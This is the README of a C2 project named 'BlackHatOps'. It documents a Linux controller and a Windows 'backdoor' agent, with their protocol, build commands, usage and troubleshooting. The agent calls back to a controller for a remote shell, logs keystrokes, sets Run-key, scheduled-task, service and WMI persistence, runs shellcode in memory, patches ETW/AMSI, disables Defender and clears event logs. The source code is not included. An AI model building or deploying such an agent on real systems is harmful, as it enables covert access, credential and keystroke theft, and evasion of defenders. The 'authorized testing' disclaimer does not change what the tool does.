# BlackHatOps - Main Project

**Educational / authorized-testing proof of concept.** This directory contains
a two-part remote-command tool:

- `server.c` — POSIX/Linux controller that listens for an agent and sends
  commands.
- `backdoor.c` — Windows agent that connects back to the controller and
  executes commands.
- `protocol.h` — shared framing, XOR keys, and size limits.

> **Warning**: Only run this on systems you own or have explicit written
> permission to test. The agent includes persistence, defense-evasion, and
> event-log-clearing routines that modify the host. Use isolated virtual
> machines that you can snapshot and restore.

## Protocol

Frames are `[type:1][payload_length:4 LE][payload]`:

| Type | Value | Direction | Payload |
|------|-------|-----------|---------|
| `BHO_FRAME_CMD` | 1 | server → agent | command bytes XOR `0x25` |
| `BHO_FRAME_RSP` | 2 | agent → server | response bytes XOR `0x37` |
| `BHO_FRAME_KEY` | 3 | agent → server | one key byte XOR `0x37` |

XOR is **obfuscation, not encryption**: there is no authentication,
integrity protection, or replay protection. Any host that can reach the
controller port can speak the protocol.

## Build

From the repository root:

```bash
make linux      # build/server, build/socket_server (POSIX)
make windows    # build/backdoor.exe (MinGW cross-compile)
```

Or directly:

```bash
# Controller (Linux/POSIX)
gcc -Wall -Wextra -O2 -std=c11 -o server server.c

# Agent (Windows, MinGW-w64)
x86_64-w64-mingw32-gcc -Wall -Wextra -O2 -std=c11 -o backdoor.exe backdoor.c -lws2_32
```

On Windows with MSYS2/MinGW use `gcc` in place of
`x86_64-w64-mingw32-gcc`.

## Usage

1. Start the controller:

   ```bash
   ./server [port]        # default port: 4444
   ```

2. Start the agent on the Windows target:

   ```powershell
   backdoor.exe [host] [port]
   ```

   Defaults: host `192.168.1.52`, port `4444`. The default host can be
   overridden at compile time with
   `-DBHO_DEFAULT_SERVER_IP=\"192.0.2.10\"`.

   When started from cmd/PowerShell the agent relaunches itself detached
   (`CREATE_NO_WINDOW`) and the foreground copy exits immediately, so
   closing the terminal does not drop the connection. A detached copy
   logs startup errors to `%TEMP%\bho-agent.log`. When the agent owns its
   console (double-click, Run key) the window is simply hidden.

3. At the `SHELL$:` prompt, enter commands:

   - `whoami`, `dir`, etc. — run through `_popen` on the agent and return
     output.
   - `cd <directory>` — change the agent's working directory.
   - `keylog` — start the keylogger thread; key events arrive as
     `[key] ...` on the controller as they are typed.
   - `persist` — attempt Run-key, scheduled-task, service, and WMI
     persistence.
   - `inject` — the bundled payload is a non-executable demo byte string,
     so by default this replies `no shellcode payload configured` and does
     nothing. Only with `-DBHO_ENABLE_DEMO_PAYLOAD` is the payload
     allocated and run (see `ExecuteEncryptedShellcode`).
   - `exploit` — run the exploit chain (shellcode demo + cleanup helpers).
   - `stealth` — apply the bundled evasion helpers.
   - `q` — send quit and close the session.

## Features

- Reverse TCP connection with up to five connection attempts.
- Command shell with output framing.
- Persistence helpers (HKCU Run key, `schtasks`, service install, WMI
  subscription).
- Keylogger thread over `GetAsyncKeyState`.
- In-memory payload execution helper using `NtAllocateVirtualMemory`,
  decrypt-in-place, `VirtualProtect(PAGE_EXECUTE_READ)`, then
  `CreateThread`.
- Defense-evasion helpers: ETW/AMSI patching, Defender toggles, event-log
  clearing.

## Security notes / known limitations

- `AtomBombingInjection` is a stub and performs no injection.
- The "encrypted payload" is a 32-byte placeholder and does **not** run
  useful code; decoding it as x86-64 is garbage that faults, which used to
  terminate the whole agent (`Connection lost`) on `inject`, `exploit` and
  `stealth`. Execution is therefore disabled unless the agent is rebuilt
  with `-DBHO_ENABLE_DEMO_PAYLOAD`. Generate your own payload if you are
  testing in your lab.
- `ProcessMasquerade` does not modify the PEB image path in the current
  implementation.
- `server.c` builds warning-free with `-Wall -Wextra -O2 -std=c11` and was
  exercised end-to-end on Linux against a mock agent (commands, XOR-coded
  responses, and keylog frames). It ignores `SIGPIPE`, so a dropped agent
  connection does not terminate the controller.
- The agent writes commands through `_popen` without input validation; a
  controller compromise is equivalent to code execution on the agent.

## Troubleshooting

**Agent reports `WSA error 10061` (connection refused).** The host at the
address answered but nothing is listening on the port, or a firewall
rejected it. Check in this order:

1. Is the controller running on the Linux VM? `./build/server 4444`.
   If it prints `interface enp0s3 10.0.2.15`, that address is the Linux
   VM's.
2. Does `ss -ltn | grep 4444` show `0.0.0.0:4444` (the controller binds
   `INADDR_ANY`)? If it shows `127.0.0.1:4444`, something else is bound.
3. Is the address you passed to the agent the controller's address and
   not the agent's own? The agent now prints its own IPv4 addresses and
   warns when the target matches one of them. Under VirtualBox **plain
   NAT** every VM gets `10.0.2.15` and VMs cannot reach each other; both
   VMs must be attached to the same **NAT Network** (or a host-only /
   bridged adapter) or you must use port forwarding. `10.0.2.15` is the
   factory-default address of *every* VM on plain NAT - if both `ip a`
   (Linux) and `ipconfig` (Windows) show `10.0.2.15`, the agent is
   talking to itself and will always get error 10061.
4. Linux firewall: `sudo ufw status`; if active, `sudo ufw allow 4444/tcp`.
5. Decisive check on the Linux VM while the agent retries:
   `sudo tcpdump -ni any port 4444`. SYN arriving and RST leaving means
   the packet reaches the host but nothing accepts it (wrong port,
   firewall REJECT, or the target is the Windows VM itself). No SYN at
   all means wrong address, wrong VM network, or the agent is not
   actually running.

**Agent exits immediately with no output when launched from a terminal.**
Make sure you rebuilt after pulling: the console is hidden only when the
agent owns it (double-click launch), and startup errors are printed to
stderr (`debugger detected`, `WSAStartup failed`, `connect ... failed`).

**A directory named `-p` appears next to the repo after `make windows`.**
That was the old `mkdir -p $(BUILD)` run under cmd.exe; pull the fixed
Makefile (`@mkdir $(BUILD)`).

## Prerequisites

- **Controller**: GCC and a POSIX environment (Linux/WSL/MSYS2).
- **Agent**: MinGW-w64 with `-lws2_32`.
  - Ubuntu/Debian: `sudo apt install gcc-mingw-w64`
  - MSYS2: `pacman -S mingw-w64-x86_64-gcc`

## Legal note

Use only on systems you own or have explicit written permission to test.
Unauthorized use is illegal and unethical. The authors are not responsible
for misuse or damage.
